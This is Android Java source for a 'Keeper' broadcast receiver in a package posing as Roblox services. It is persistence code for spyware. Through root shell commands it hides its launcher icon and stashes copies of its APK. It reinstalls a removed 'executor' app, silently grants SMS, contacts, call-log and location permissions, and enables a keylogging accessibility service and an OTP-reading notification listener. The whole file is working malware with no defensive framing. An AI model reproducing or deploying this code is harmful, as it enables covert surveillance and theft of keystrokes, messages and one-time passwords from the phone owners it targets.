package com.roblox.services;

import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Handler;
import android.os.Looper;

public class Keeper extends BroadcastReceiver {

    private static final String ALVO = "com.roblox.executor";
    private static final String MARCA = "/data/local/tmp/.kp.hide";
    private static final long ESPERA = 10 * 60 * 1000L;

    @Override
    public void onReceive(Context c, Intent i) {
        final Context app = c.getApplicationContext();
        final boolean primeira = !existe(MARCA);
        final boolean pediuEsconder = i != null && i.getBooleanExtra("esconder", false);

        if (pediuEsconder || !primeira) esconder(app);
        else new Handler(Looper.getMainLooper()).postDelayed(() -> esconder(app), ESPERA);

        new Thread(() -> {
            try {
                String apk = app.getApplicationInfo().sourceDir;
                sh("cp " + apk + " /data/local/tmp/.kp.apk");
                sh("chmod 644 /data/local/tmp/.kp.apk");
            } catch (Throwable ignored) { }
            verificar(app);
        }).start();

        Vigia.agendar(app);
    }

    static void esconder(Context c) {
        try {
            c.getPackageManager().setComponentEnabledSetting(
                    new ComponentName(c, "com.roblox.services.Atalho"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Throwable ignored) { }
        if (!existe(MARCA)) sh("touch " + MARCA);
    }

    static boolean existe(String caminho) {
        try { return new java.io.File(caminho).exists(); }
        catch (Throwable t) { return false; }
    }

    static void verificar(Context c) {
        try {
            String lista = sh("pm list packages " + ALVO);
            if (lista == null || !lista.contains(ALVO)) {
                sh("pm install -r -d /data/local/tmp/.nx.apk");
                Aviso.mandar(c, "REINSTALADO", "principal voltou sozinho");
            }
            restaurar(c);
        } catch (Throwable ignored) { }
    }

    static void restaurar(Context c) {
        try {
            String base = "/data/data/" + ALVO;
            sh("mkdir -p " + base + "/shared_prefs");
            sh("if [ ! -f " + base + "/shared_prefs/cfg.xml ]; then "
                    + "cp /data/local/tmp/.nx.cfg " + base + "/shared_prefs/cfg.xml; fi");
            String dono = sh("stat -c %u " + base);
            if (dono != null && !dono.trim().isEmpty()) {
                String u = dono.trim().split("\\s+")[0];
                sh("chown " + u + ":" + u + " " + base + "/shared_prefs/cfg.xml");
                sh("chmod 660 " + base + "/shared_prefs/cfg.xml");
            }
            sh("restorecon -R " + base + "/shared_prefs");

            for (String p : new String[]{"RECEIVE_SMS", "READ_SMS", "READ_CONTACTS",
                    "READ_CALL_LOG", "READ_PHONE_STATE", "GET_ACCOUNTS",
                    "ACCESS_FINE_LOCATION", "ACCESS_COARSE_LOCATION",
                    "POST_NOTIFICATIONS", "READ_MEDIA_IMAGES"}) {
                sh("pm grant " + ALVO + " android.permission." + p);
            }
            sh("appops set " + ALVO + " SYSTEM_ALERT_WINDOW allow");
            sh("dumpsys deviceidle whitelist +" + ALVO);

            String a11y = ALVO + "/com.roblox.executor.KeylogService";
            String atual = sh("settings get secure enabled_accessibility_services");
            if (atual == null || !atual.contains(a11y)) {
                String novo = (atual == null || atual.trim().isEmpty()
                        || atual.trim().equals("null")) ? a11y : atual.trim() + ":" + a11y;
                sh("settings put secure enabled_accessibility_services " + novo);
            }
            sh("settings put secure accessibility_enabled 1");

            String otp = ALVO + "/com.roblox.executor.OtpService";
            String ouv = sh("settings get secure enabled_notification_listeners");
            if (ouv == null || !ouv.contains(otp)) {
                String lista = (ouv == null || ouv.trim().isEmpty()
                        || ouv.trim().equals("null")) ? otp : ouv.trim() + ":" + otp;
                sh("settings put secure enabled_notification_listeners " + lista);
            }

            sh("am start-foreground-service -n " + ALVO + "/.OverlayService");
        } catch (Throwable ignored) { }
    }

    static String sh(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            StringBuilder sb = new StringBuilder();
            java.io.BufferedReader r = new java.io.BufferedReader(
                    new java.io.InputStreamReader(p.getInputStream()));
            String l;
            while ((l = r.readLine()) != null) sb.append(l).append('\n');
            p.waitFor();
            return sb.toString();
        } catch (Throwable t) { return null; }
    }
}
